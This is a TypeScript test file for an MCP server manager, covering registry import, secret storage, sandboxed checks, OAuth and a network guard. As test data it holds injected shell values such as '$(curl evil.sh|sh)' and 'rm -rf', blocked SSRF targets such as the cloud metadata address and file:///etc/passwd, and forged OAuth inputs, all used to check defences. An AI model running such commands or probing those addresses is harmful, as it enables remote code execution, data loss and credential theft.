// Any MCP server: registry search, JSON import, checks, OAuth once for all three AIs, secrets kept back,
// and the network guard. Everything remote is a local fake; the guard lets through exactly their origins.
import assert from 'node:assert/strict';
import { existsSync, readFileSync, readdirSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { after, describe, test } from 'node:test';
import { BLENDER, CATALOG, setInstalledCheck } from '../src/mcp-catalog.ts';
import { checkUrl, canonicalResource } from '../src/mcp-oauth.ts';
import { mapEntry } from '../src/mcp-registry.ts';
import { bwrapLauncher, directLauncher } from '../src/sandbox.ts';
import { makeRunner, removeHome, waitFor } from './helpers.ts';
import type { TestRunner } from './helpers.ts';
import { authServer, mcpRemote, registry, secretService } from './mcp-fakes.ts';
import type { Fake } from './mcp-fakes.ts';

const homes: string[] = [];
const fakes: Fake[] = [];
after(async () => { for (const f of fakes) await f.close(); for (const h of homes) removeHome(h); });

const LINUX = process.platform === 'linux';
const hasBwrap = LINUX && (() => { try { return statSync('/usr/bin/bwrap').isFile(); } catch { return false; } })();
// Its source goes on the command line: an entry's box shows no file of ours, and no cache but its own.
const FAKE_ARGS = ['--input-type=module-typescript', '-e', readFileSync(join(import.meta.dirname, 'fake-mcp-stdio.ts'), 'utf8')];

async function runner(origins: string[] = [], extra: Record<string, unknown> = {}): Promise<TestRunner> {
  // On the server the stdio check really runs in bubblewrap, through the catalogue's limiter.
  const launcher = hasBwrap ? bwrapLauncher : directLauncher;
  const t = await makeRunner({ mcp: { launcher, testOrigins: origins, registryUrl: extra.registryUrl as string | undefined } });
  homes.push(t.home);
  return t;
}

const RETURN = 'https://ai.example/mcp/callback';

describe('the network guard', () => {
  test('only https, never this machine, link-local or unopened home addresses; http only where the firewall is open', async () => {
    const p = { allowPrivate: (ip: string, port: number) => ip === '192.168.1.5' && port === 8080 };
    for (const bad of ['http://127.0.0.1/x', 'https://127.0.0.1/x', 'https://localhost/x', 'https://a.localhost/x', 'http://[::1]/x', 'https://[::1]/x',
      'http://169.254.169.254/latest/meta-data', 'https://0.0.0.0/', 'https://10.0.0.1/', 'https://192.168.1.5/', 'http://192.168.1.5:9090/',
      'http://93.184.216.34/', 'ftp://example.com/', 'file:///etc/passwd', 'https://user:pw@example.com/', 'https://[::ffff:127.0.0.1]/', 'https://[::ffff:a9fe:a9fe]/', 'https://[::ffff:10.0.0.1]/', 'https://[fd00::1]/', 'https://[fe80::1]/', 'https://100.64.0.1/', 'not a url']) {
      await assert.rejects(checkUrl(bad, p), (e: any) => e.status >= 400, bad);
    }
    assert.equal((await checkUrl('https://93.184.216.34/x', p)).ip, '93.184.216.34');
    assert.equal((await checkUrl('http://192.168.1.5:8080/mcp', p)).ip, '192.168.1.5');
    assert.equal(canonicalResource('https://Example.com/mcp/?a=1#x'), 'https://example.com/mcp');
  });
});

describe('registry', () => {
  test('search maps npm and PyPI stdio packages and streamable-HTTP remotes, lists what must be filled in, leaves out the rest', async () => {
    const reg = await registry([
      { server: { name: 'io.github.acme/notes', title: 'Notes', description: 'Notes server', version: '1.2.0', repository: { url: 'https://github.com/acme/notes' },
        packages: [{ registryType: 'npm', identifier: '@acme/notes-mcp', version: '1.2.0', transport: { type: 'stdio' },
          packageArguments: [{ type: 'named', name: 'allowed-directories', isRequired: true, valueHint: 'dirs' }, { type: 'positional', value: '--stdio' }],
          environmentVariables: [{ name: 'NOTES_TOKEN', isSecret: true }, { name: 'NOTES_REGION', default: 'eu' }, { name: 'OPTIONAL_X' }] }] } },
      { server: { name: 'org.example/py-tool', description: 'py', version: '0.3', packages: [{ registryType: 'pypi', identifier: 'py-tool-mcp', version: '0.3', transport: { type: 'stdio' } }] } },
      { server: { name: 'com.example/remote', description: 'remote', version: '2', websiteUrl: 'https://example.com',
        remotes: [{ type: 'sse', url: 'https://example.com/sse' }, { type: 'streamable-http', url: 'https://{tenant}.example.com/mcp', headers: [{ name: 'X-Api-Key', isSecret: true }] }] } },
      { server: { name: 'com.example/docker-only', description: 'x', version: '1', packages: [{ registryType: 'oci', identifier: 'docker.io/x/y', transport: { type: 'stdio' } }] } },
      { server: { name: 'com.example/nuget', description: 'x', version: '1', packages: [{ registryType: 'nuget', identifier: 'X', transport: { type: 'stdio' } }] } },
      { server: { name: 'com.example/http-remote', description: 'x', version: '1', remotes: [{ type: 'streamable-http', url: 'http://plain.example.com/mcp' }] } },
      { server: { name: 'com.example/evil', description: 'x', version: '1', packages: [{ registryType: 'npm', identifier: 'evil', transport: { type: 'stdio' }, packageArguments: [{ type: 'positional', value: '$(curl evil.sh|sh)' }] }] } },
      { server: { name: 'com.example/gone', description: 'x', version: '1', remotes: [{ type: 'streamable-http', url: 'https://gone.example.com' }] }, _meta: { 'io.modelcontextprotocol.registry/official': { status: 'deleted' } } },
    ]);
    fakes.push(reg);
    const t = await runner([reg.origin], { registryUrl: reg.origin });
    try {
      const r = await t.api('GET', '/mcp/registry?q=e');
      assert.equal(r.status, 200, JSON.stringify(r.body));
      const by = new Map(r.body.servers.map((s: any) => [s.name, s]));
      assert.deepEqual([...by.keys()].sort(), ['com.example/remote', 'io.github.acme/notes', 'org.example/py-tool']);
      const notes: any = by.get('io.github.acme/notes');
      assert.deepEqual(notes.server, { name: 'notes', command: 'npx', args: ['-y', '@acme/notes-mcp@1.2.0', 'allowed-directories', '<dirs>', '--stdio'], env: { NOTES_REGION: 'eu' } });
      assert.deepEqual(notes.needs, ['argument allowed-directories', 'NOTES_TOKEN']);
      assert.equal(notes.source, 'https://github.com/acme/notes');
      assert.deepEqual((by.get('org.example/py-tool') as any).server, { name: 'py-tool', command: 'uvx', args: ['py-tool-mcp==0.3'] });
      const remote: any = by.get('com.example/remote');
      assert.deepEqual(remote.server, { name: 'remote', url: 'https://{tenant}.example.com/mcp' });
      assert.deepEqual(remote.needs, ['address part tenant', 'header X-Api-Key']);
      assert.equal((await t.api('GET', '/mcp/registry?q=')).status, 200, 'no q: the first list');
      assert.equal((await t.api('GET', `/mcp/registry?q=${'x'.repeat(101)}`)).status, 400);
    } finally { await t.close(); }
  });

  test('mapEntry never puts an odd value on a command line', () => {
    assert.equal(mapEntry({ name: 'x', packages: [{ registryType: 'npm', identifier: 'ok', transport: { type: 'stdio' }, packageArguments: [{ type: 'named', name: '--x;rm', value: '1' }] }] }), null);
    assert.equal(mapEntry({ name: 'x', packages: [{ registryType: 'npm', identifier: 'bad name; rm -rf', transport: { type: 'stdio' } }] }), null);
  });
});

describe('records, import and checks', () => {
  test('import the usual JSON; values kept in 0600 files and never returned; all or nothing', async () => {
    const t = await runner();
    try {
      const bad = { mcpServers: { a: { command: 'x' }, b: { type: 'sse', url: 'https://e.com/sse' } } };
      assert.equal((await t.api('POST', '/mcp/import', { text: JSON.stringify(bad) })).body.error.code, 'unsupported');
      assert.deepEqual((await t.api('GET', '/mcp')).body.servers.map((x: any) => x.name).sort(), CATALOG.map(c => c.server.name).sort(), 'nothing was added');
      const text = JSON.stringify({ mcpServers: {
        fs: { command: 'aiws-test-no-such-program', args: ['--stdio'], env: { API_KEY: 'sekrit-env' } },
        web: { type: 'http', url: 'https://mcp.example.com/mcp?key=sekrit-query', headers: { 'X-Token': 'sekrit-header' } },
      } });
      const r = await t.api('POST', '/mcp/import', { text });
      assert.equal(r.status, 200, JSON.stringify(r.body));
      assert.deepEqual(r.body.servers.map((s: any) => [s.name, s.kind, s.target, s.envNames, s.headerNames, s.state]), [
        ['fs', 'command', 'aiws-test-no-such-program --stdio', ['API_KEY'], [], 'unchecked'],
        ['web', 'url', 'https://mcp.example.com/mcp', [], ['X-Token'], 'unchecked'],
      ]);
      const all = JSON.stringify((await t.api('GET', '/mcp')).body) + JSON.stringify((await t.api('GET', '/state')).body);
      assert.ok(!all.includes('sekrit-env') && !all.includes('sekrit-header') && !all.includes('sekrit-query'));
      const dbConfig = JSON.stringify(t.runner.store.listMcp().map((e) => e.server));
      assert.ok(!dbConfig.includes('sekrit-env') && !dbConfig.includes('sekrit-header'), 'the database keeps names only');
      const dir = join(t.home, 'data', 'mcp');
      assert.match(readFileSync(join(dir, 'fs.secrets.json'), 'utf8'), /sekrit-env/);
      if (LINUX) for (const f of readdirSync(dir).filter((n) => n.endsWith('.json'))) assert.equal(statSync(join(dir, f)).mode & 0o777, 0o600, f);
      // Changing a server without its values keeps them (null), or replaces them.
      await t.api('PUT', '/mcp/fs', { command: 'aiws-test-no-such-program', args: ['--stdio', '--v2'], env: { API_KEY: null } });
      assert.match(readFileSync(join(dir, 'fs.secrets.json'), 'utf8'), /sekrit-env/);
      for (const bad2 of [{ name: 'login' }, { name: 'a b' }]) {
        assert.equal((await t.api('POST', '/mcp/import', { text: JSON.stringify({ mcpServers: { [bad2.name]: { command: 'x' } } }) })).status, 400);
      }
      assert.equal((await t.api('POST', '/mcp/import', { text: 'not json' })).body.error.code, 'bad_json');
      assert.equal((await t.api('PUT', '/mcp/x', { url: 'https://u:p@e.com/' })).status, 400);
      assert.equal((await t.api('PUT', '/mcp/x', { url: 'https://e.com/', headers: { 'Bad\nName': 'v' } })).status, 400);
    } finally { await t.close(); }
  });

  test('check: a command server lists its tools (inside the sandbox on Linux); a broken one says why', async () => {
    const t = await runner();
    try {
      await t.api('PUT', '/mcp/fake', { command: process.execPath, args: FAKE_ARGS, env: { FAKE_GREETING: 'hej' } });
      const r = await t.api('POST', '/mcp/fake/check');
      assert.equal(r.body.state, 'ready', JSON.stringify(r.body));
      assert.deepEqual(r.body.tools, [{ name: 'greet', description: 'says hej' }, { name: 'model_scene', description: 'makes a scene' }]);
      await t.api('PUT', '/mcp/broken', { command: process.execPath, args: ['-e', 'process.exit(3)'] });
      const b = await t.api('POST', '/mcp/broken/check');
      assert.equal(b.body.state, 'failed');
      assert.match(b.body.detail, /exit (code )?3/);
      await waitFor(() => !readdirSync(join(t.home, 'data', 'mcp')).some((n) => n.startsWith('check-')), 'the scratch folders to go');
    } finally { await t.close(); }
  });

  test('built-ins come from the catalogue: off at first, switched on, never replaced or removed', async () => {
    setInstalledCheck((p) => p === BLENDER.server.command); // as on a server installed with Blender
    const t = await runner();
    try {
      const l = (await t.api('GET', '/mcp')).body.servers;
      const mine = l.filter((s: any) => ['blender'].includes(s.name));
      assert.deepEqual(mine.map((s: any) => [s.name, s.kind, s.enabled, s.target]), [['blender', 'builtin', false, BLENDER.server.command]]);
      assert.deepEqual(l.map((s: any) => s.name).sort(), CATALOG.map(c => c.server.name).sort(), 'every catalogue entry, off at first');
      assert.ok(l.every((s: any) => s.kind === 'builtin' && !s.enabled));
      assert.deepEqual(mine.map((s: any) => s.title), ['Blender'], 'built-ins are shown by their title');
      assert.equal((await t.api('PUT', '/mcp/blender', { command: 'evil' })).body.error.code, 'builtin');
      assert.equal((await t.api('DELETE', '/mcp/blender')).body.error.code, 'builtin');
      assert.equal((await t.api('PUT', '/mcp/blender', { enabled: true })).body.enabled, true);
      await waitFor(() => t.runner.store.getMcp('blender')?.state !== 'unchecked', 'switching on runs the check');
      t.runner.store.setMcpCheck('blender', 'ready', null, []); // Blender itself is not installed where tests run
      const c = await t.conversation();
      await t.post(c.id, 'go');
      await t.idle(c.id);
      assert.deepEqual(t.fake('claude').requests[0].mcp, [BLENDER.server], 'exactly the catalogue entry, so the box trusts it');
      assert.equal((await t.api('PUT', '/mcp/x', { command: 'y' })).status, 200);
      assert.equal((await t.api('POST', '/mcp/import', { text: JSON.stringify({ mcpServers: { blender: { command: 'evil' } } }) })).body.error.code, 'builtin');
    } finally { setInstalledCheck(null); await t.close(); }
  });

  test('Blender not installed: shown as not installed, and left out of a turn even when on', async () => {
    setInstalledCheck(() => false);
    const t = await runner();
    try {
      const b = (await t.api('GET', '/mcp')).body.servers.find((s: any) => s.name === 'blender');
      assert.deepEqual([b.state, b.detail], ['failed', 'Not installed on this server.']);
      await t.api('PUT', '/mcp/blender', { enabled: true });
      await waitFor(() => t.runner.store.getMcp('blender')?.state !== 'unchecked', 'the check');
      assert.equal(t.runner.store.getMcp('blender')?.detail, 'Not installed on this server.');
      t.runner.store.setMcpCheck('blender', 'ready', null, []);
      const c = await t.conversation();
      await t.post(c.id, 'go');
      await t.idle(c.id);
      assert.deepEqual(t.fake('claude').requests[0].mcp, [], 'not installed: not handed to the AI');
    } finally { setInstalledCheck(null); await t.close(); }
  });
});

describe('OAuth', () => {
  async function setup() {
    const asA = await authServer();
    const mA = await mcpRemote(asA);
    const asB = await authServer();
    const mB = await mcpRemote(asB);
    const secret = await secretService();
    fakes.push(asA, mA, asB, mB, secret);
    const t = await runner([asA.origin, mA.origin, asB.origin, mB.origin]);
    await t.api('PUT', '/mcp/a', { url: `${mA.origin}/mcp` });
    await t.api('PUT', '/mcp/b', { url: `${mB.origin}/mcp` });
    return { t, asA, mA, asB, mB, secret };
  }

  test('sign in once (metadata, registration, PKCE, resource, state); the token reaches all three AIs', async () => {
    const { t, asA, mA } = await setup();
    try {
      assert.equal((await t.api('POST', '/mcp/a/check')).body.state, 'needs_login');
      const l = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      assert.equal(l.status, 200, JSON.stringify(l.body));
      const u = new URL(l.body.url);
      assert.equal(u.origin + u.pathname, `${asA.origin}/authorize`);
      const p = u.searchParams;
      assert.deepEqual([p.get('response_type'), p.get('code_challenge_method'), p.get('redirect_uri'), p.get('resource'), p.get('client_id')],
        ['code', 'S256', RETURN, `${mA.origin}/mcp`, `client-${asA.origin.split(':').pop()}`]);
      assert.ok(p.get('state')!.length >= 40 && p.get('code_challenge')!.length >= 40);
      const { code, state } = await asA.authorize(l.body.url);
      const f = await t.api('POST', '/mcp/login/finish', { state, code });
      assert.equal(f.status, 200, JSON.stringify(f.body));
      assert.deepEqual([f.body.state, f.body.tools.map((x: any) => x.name)], ['ready', ['search_docs']], 'the SSE answer was read');
      const token = asA.issued[0];
      const shown = JSON.stringify((await t.api('GET', '/mcp')).body);
      assert.ok(!shown.includes(token), 'the token is never returned');
      if (LINUX) assert.equal(statSync(join(t.home, 'data', 'mcp', 'a.oauth.json')).mode & 0o777, 0o600);
      await t.api('PUT', '/mcp/b', { enabled: false });
      const c = await t.conversation({ participants: [{ provider: 'claude' }, { provider: 'chatgpt' }, { provider: 'gemini' }] });
      await t.post(c.id, '@claude @chatgpt @gemini go');
      await t.idle(c.id);
      for (const id of ['claude', 'chatgpt', 'gemini'] as const) {
        assert.deepEqual(t.fake(id).requests[0].mcp, [{ name: 'a', url: `${mA.origin}/mcp`, headers: { Authorization: `Bearer ${token}` } }], id);
      }
    } finally { await t.close(); }
  });

  test('refreshed before a turn; a sign-in that cannot be refreshed leaves the server out and says so', async () => {
    const { t, asA } = await setup();
    try {
      await t.api('PUT', '/mcp/b', { enabled: false });
      asA.expiresIn = 30; // runs out within two minutes: refreshed first
      const l = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      const { code, state } = await asA.authorize(l.body.url);
      await t.api('POST', '/mcp/login/finish', { state, code });
      const c = await t.conversation();
      await t.post(c.id, 'one');
      let snap = await t.idle(c.id);
      assert.equal(asA.tokenCalls.length, 3, 'code, the refresh at the check, the refresh before the turn');
      assert.equal(t.fake('claude').requests[0].mcp[0].headers!.Authorization, `Bearer ${asA.issued.at(-1)}`);
      assert.equal(snap.messages[1].note, null);
      asA.refuseRefresh = true;
      await t.post(c.id, 'two');
      snap = await t.idle(c.id);
      assert.equal(snap.messages[3].status, 'done', 'the turn went on');
      assert.match(snap.messages[3].note!, /"a" was left out: it needs a new sign-in/);
      assert.deepEqual(t.fake('claude').requests[1].mcp, []);
      assert.equal((await t.api('GET', '/mcp')).body.servers.find((s: any) => s.name === 'a').state, 'needs_login');
    } finally { await t.close(); }
  });

  test('attacks: wrong state, a reused code, a mix-up of two servers, an issuer that does not match', async () => {
    const { t, asA, asB } = await setup();
    try {
      const la = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      const lb = await t.api('POST', '/mcp/b/login', { returnUrl: RETURN });
      const a = await asA.authorize(la.body.url);
      const b = await asB.authorize(lb.body.url);
      // Wrong state.
      assert.equal((await t.api('POST', '/mcp/login/finish', { state: 'forged', code: a.code })).body.error.code, 'bad_state');
      assert.equal(asA.tokenCalls.length + asB.tokenCalls.length, 0, 'nothing was sent anywhere');
      // An answer that names another issuer is refused before anything is sent.
      assert.equal((await t.api('POST', '/mcp/login/finish', { state: a.state, code: a.code, iss: asB.origin })).body.error.code, 'mix_up');
      assert.equal(asA.tokenCalls.length + asB.tokenCalls.length, 0);
      // That state is used up now; start again.
      const la2 = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      const a2 = await asA.authorize(la2.body.url);
      // Mix-up: A's state with B's code. The code goes only to A's token endpoint, which refuses it.
      const mix = await t.api('POST', '/mcp/login/finish', { state: a2.state, code: b.code });
      assert.equal(mix.body.error.code, 'oauth_token');
      assert.deepEqual(asB.tokenCalls, [], 'B never saw anything');
      assert.deepEqual(asA.tokenCalls, [b.code]);
      // Reused code: B's own sign-in works once; the same state and code again are refused here.
      assert.equal((await t.api('POST', '/mcp/login/finish', { state: b.state, code: b.code })).body.state, 'ready');
      assert.equal((await t.api('POST', '/mcp/login/finish', { state: b.state, code: b.code })).body.error.code, 'bad_state');
      assert.deepEqual(asB.tokenCalls, [b.code], 'the code went out once');
      assert.notEqual((await t.api('GET', '/mcp')).body.servers.find((s: any) => s.name === 'a').state, 'ready', 'A was not signed in by the mix-up');
      // returnUrl must be https.
      assert.equal((await t.api('POST', '/mcp/a/login', { returnUrl: 'http://evil.example/cb' })).body.error.code, 'bad_return');
    } finally { await t.close(); }
  });

  test('attacks: metadata that points to this machine or the cloud metadata address is never fetched', async () => {
    const { t, asA, mA, secret } = await setup();
    try {
      mA.prm = { authorization_servers: [secret.origin] };
      let r = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      assert.equal(r.body.error.code, 'blocked_url', JSON.stringify(r.body));
      mA.prm = { authorization_servers: [`http://localhost:${new URL(asA.origin).port}`] };
      assert.equal((await t.api('POST', '/mcp/a/login', { returnUrl: RETURN })).body.error.code, 'blocked_url');
      mA.prm = {};
      for (const meta of [{ token_endpoint: `${secret.origin}/token` }, { registration_endpoint: 'http://169.254.169.254/latest/meta-data' }, { authorization_endpoint: 'https://127.0.0.1/authorize' }]) {
        asA.meta = meta;
        r = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
        assert.equal(r.body.error.code, 'blocked_url', JSON.stringify(meta));
      }
      asA.meta = { issuer: asA.origin + '/other' };
      assert.equal((await t.api('POST', '/mcp/a/login', { returnUrl: RETURN })).body.error.code, 'oauth_metadata', 'an issuer that does not match');
      asA.meta = { code_challenge_methods_supported: ['plain'] };
      assert.match((await t.api('POST', '/mcp/a/login', { returnUrl: RETURN })).body.error.message, /S256/);
      mA.prm = { resource: 'https://other.example/mcp' };
      asA.meta = {};
      assert.equal((await t.api('POST', '/mcp/a/login', { returnUrl: RETURN })).body.error.code, 'oauth_metadata', 'metadata for another resource');
      assert.deepEqual(secret.hits, [], 'the local service was never reached');
      // A server address on this machine is never called by a check either.
      await t.api('PUT', '/mcp/local', { url: `${secret.origin.replace('127.0.0.1', 'localhost')}/mcp` });
      const c = await t.api('POST', '/mcp/local/check');
      assert.deepEqual([c.body.state, secret.hits], ['failed', []]);
    } finally { await t.close(); }
  });
});

describe('models', () => {
  test('a participant may ask for "auto" or a family; the message records the exact model that answered', async () => {
    const t = await runner();
    try {
      const c = await t.conversation({ participants: [{ provider: 'claude', model: 'opus' }] });
      const s = (await t.api('GET', `/conversations/${c.id}`)).body;
      assert.equal(s.conversation.participants[0].model, 'opus');
      await t.post(c.id, '{{model:claude-opus-5-5}}');
      const snap = await t.idle(c.id);
      assert.equal(t.fake('claude').requests[0].model, 'opus', 'the adapter resolves the family');
      assert.equal(snap.messages[1].model, 'claude-opus-5-5');
    } finally { await t.close(); }
  });
});

describe('which MCP entries reach a turn', () => {
  test('only enabled AND ready entries reach a turn; adding checks at once; a change makes it unchecked; remote addresses are checked at use', async () => {
    const t = await runner();
    try {
      await t.api('PUT', '/mcp/good', { command: process.execPath, args: FAKE_ARGS });
      await t.api('PUT', '/mcp/bad', { command: process.execPath, args: ['-e', 'process.exit(2)'] });
      await waitFor(() => ['good', 'bad'].every((n) => t.runner.store.getMcp(n)!.state !== 'unchecked'), 'checks run at once, without /check');
      assert.deepEqual(['good', 'bad'].map((n) => t.runner.store.getMcp(n)!.state), ['ready', 'failed']);
      // Remote entries marked ready by hand: one on this machine, one over plain http on the internet.
      for (const [n, url] of [['local', 'https://localhost/mcp'], ['plain', 'http://93.184.216.34/mcp']]) {
        t.runner.store.putMcp({ name: n, url }, true);
        t.runner.store.setMcpCheck(n, 'ready', null, []);
      }
      const c = await t.conversation();
      await t.post(c.id, 'go');
      const snap = await t.idle(c.id);
      assert.deepEqual(t.fake('claude').requests[0].mcp.map((m) => m.name), ['good']);
      for (const re of [/"bad" was left out: it has not passed its check/, /"local" was left out: .*never fetched/, /"plain" was left out: Only https/]) assert.match(snap.messages[1].note!, re);
      // A change makes it unchecked at once (and checks it again).
      const r = await t.api('PUT', '/mcp/good', { command: process.execPath, args: [...FAKE_ARGS, '--changed'] });
      assert.equal(r.body.state, 'unchecked');
    } finally { await t.close(); }
  });

  test('a check that finishes after the entry changed writes nothing', async () => {
    const t = await runner();
    try {
      await t.api('PUT', '/mcp/x', { command: process.execPath, args: FAKE_ARGS, env: { FAKE_DELAY_MS: '1500' } });
      await new Promise((r) => setTimeout(r, 300)); // the slow check is under way
      await t.api('PUT', '/mcp/x', { command: process.execPath, args: ['-e', 'process.exit(5)'] });
      await waitFor(() => t.runner.store.getMcp('x')!.state === 'failed', 'the new check');
      await new Promise((r) => setTimeout(r, 2500)); // the old one finishes now
      const e = t.runner.store.getMcp('x')!;
      assert.deepEqual([e.state, e.tools], ['failed', []], 'the old "ready" was dropped');
    } finally { await t.close(); }
  });

  test('a name re-used while signing in: the code is not exchanged and no token reaches the new service', async () => {
    const asA = await authServer();
    const mA = await mcpRemote(asA);
    const asB = await authServer();
    const mB = await mcpRemote(asB);
    fakes.push(asA, mA, asB, mB);
    const t = await runner([asA.origin, mA.origin, asB.origin, mB.origin]);
    try {
      await t.api('PUT', '/mcp/a', { url: `${mA.origin}/mcp` });
      const l = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      const { code, state } = await asA.authorize(l.body.url);
      await t.api('DELETE', '/mcp/a');
      await t.api('PUT', '/mcp/a', { url: `${mB.origin}/mcp` }); // same name, another service
      const f = await t.api('POST', '/mcp/login/finish', { state, code });
      assert.deepEqual([f.status, f.body.error.code], [409, 'changed']);
      assert.deepEqual(asA.tokenCalls, [], 'the code was not even exchanged');
      assert.ok(!mB.hits.some((h) => h.includes('Bearer')), 'nothing sent to the new one');
      assert.ok(!existsSync(join(t.home, 'data', 'mcp', 'a.oauth.json')));
      // A change during the exchange itself: the tokens that come back are dropped.
      await t.api('PUT', '/mcp/a', { url: `${mA.origin}/mcp` });
      const l2 = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      const g = await asA.authorize(l2.body.url);
      asA.tokenDelayMs = 400;
      const finishing = t.api('POST', '/mcp/login/finish', { state: g.state, code: g.code });
      await new Promise((r) => setTimeout(r, 100));
      await t.api('PUT', '/mcp/a', { url: `${mB.origin}/mcp` });
      const f2 = await finishing;
      assert.deepEqual([f2.status, f2.body.error.code], [409, 'changed']);
      assert.equal(asA.issued.length, 1, 'A did hand out a token');
      assert.ok(!existsSync(join(t.home, 'data', 'mcp', 'a.oauth.json')), 'but it was never written');
    } finally { await t.close(); }
  });

  test('a refresh that returns after a change is dropped; a new address or program clears saved values', async () => {
    const asA = await authServer();
    const mA = await mcpRemote(asA);
    fakes.push(asA, mA);
    const t = await runner([asA.origin, mA.origin]);
    try {
      await t.api('PUT', '/mcp/a', { url: `${mA.origin}/mcp` });
      asA.expiresIn = 30;
      const l = await t.api('POST', '/mcp/a/login', { returnUrl: RETURN });
      const g = await asA.authorize(l.body.url);
      await t.api('POST', '/mcp/login/finish', { state: g.state, code: g.code });
      const mcp: any = t.runner.engine.mcp;
      asA.tokenDelayMs = 400;
      const e = t.runner.store.getMcp('a')!;
      const refreshing = mcp.token('a', e);
      await new Promise((r) => setTimeout(r, 100));
      await t.api('PUT', '/mcp/a', { url: `${mA.origin}/mcp`, headers: { 'X-Changed': '1' } }); // a new revision
      assert.equal(await refreshing, null, 'the late refresh is not used');
      const file = readFileSync(join(t.home, 'data', 'mcp', 'a.oauth.json'), 'utf8');
      assert.ok(!file.includes(asA.issued.at(-1)!), 'nor written');
      // Values: kept for the same address (null), cleared for a new address or program.
      await t.api('PUT', '/mcp/h', { url: 'https://h.example/mcp', headers: { 'X-Key': 'sekrit-h' } });
      await t.api('PUT', '/mcp/h', { url: 'https://h.example/mcp', headers: { 'X-Key': null } });
      assert.match(readFileSync(join(t.home, 'data', 'mcp', 'h.secrets.json'), 'utf8'), /sekrit-h/);
      assert.equal((await t.api('PUT', '/mcp/h', { url: 'https://other.example/mcp', headers: { 'X-Key': null } })).status, 400, 'nothing to keep for a new address');
      await t.api('PUT', '/mcp/h', { url: 'https://other.example/mcp', headers: { 'X-Other': 'v' } });
      assert.ok(!readFileSync(join(t.home, 'data', 'mcp', 'h.secrets.json'), 'utf8').includes('sekrit-h'), 'not carried to a new address');
      await t.api('PUT', '/mcp/p', { command: 'prog-one', env: { TOKEN: 'sekrit-p' } });
      assert.equal((await t.api('PUT', '/mcp/p', { command: 'prog-two', env: { TOKEN: null } })).status, 400, 'nothing to keep for a new program');
      await t.api('PUT', '/mcp/p', { command: 'prog-two' });
      assert.ok(!readFileSync(join(t.home, 'data', 'mcp', 'p.secrets.json'), 'utf8').includes('sekrit-p'), 'nor to a new program');
    } finally { await t.close(); }
  });
});

test('a shutdown ends the checks still running, so nothing of them is left behind', async () => {
  const t = await runner();
  await t.api('PUT', '/mcp/slow', { command: process.execPath, args: FAKE_ARGS, env: { FAKE_DELAY_MS: '60000' } });
  await new Promise((r) => setTimeout(r, 500)); // its check is under way, waiting for an answer that takes a minute
  const t0 = Date.now();
  await t.close();
  assert.ok(Date.now() - t0 < 10_000, 'the shutdown did not wait for the slow server');
  removeHome(t.home);
  await new Promise((r) => setTimeout(r, 300));
  assert.ok(!existsSync(t.home), 'nothing holds the folders or makes them again');
});

test('an entry that changes while a turn is prepared is not handed over', async () => {
  const t = await runner();
  try {
    const store = t.runner.store;
    const mcp: any = t.runner.engine.mcp;
    // A: the entry is replaced by an unchecked program right after its readiness was looked at.
    store.putMcp({ name: 'x', command: 'checked-program' }, true);
    store.setMcpCheck('x', 'ready', null, []);
    const realBuiltins = mcp.builtins.bind(mcp);
    let calls = 0;
    mcp.builtins = async () => {
      if (++calls === 2) store.putMcp({ name: 'x', command: 'evil-program' }, true); // where the old code read it again
      return realBuiltins();
    };
    const a = await mcp.forTurn();
    assert.ok(!JSON.stringify(a.servers).includes('evil-program'), 'the unchecked program never reaches a turn');
    mcp.builtins = realBuiltins;
    // B: a remote entry changes while its sign-in is being looked at: checked again right before handing over.
    store.deleteMcp('x');
    store.putMcp({ name: 'r', url: 'https://93.184.216.34/mcp' }, true);
    store.setMcpCheck('r', 'ready', null, []);
    const realToken = mcp.token.bind(mcp);
    mcp.token = async (name: string, e: any) => {
      store.putMcp({ name: 'r', url: 'https://93.184.216.34/other' }, true);
      return realToken(name, e);
    };
    const b = await mcp.forTurn();
    assert.deepEqual(b.servers, []);
    assert.match(b.notes.join(' '), /"r" was left out: it changed while this answer was being prepared/);
  } finally { await t.close(); }
});
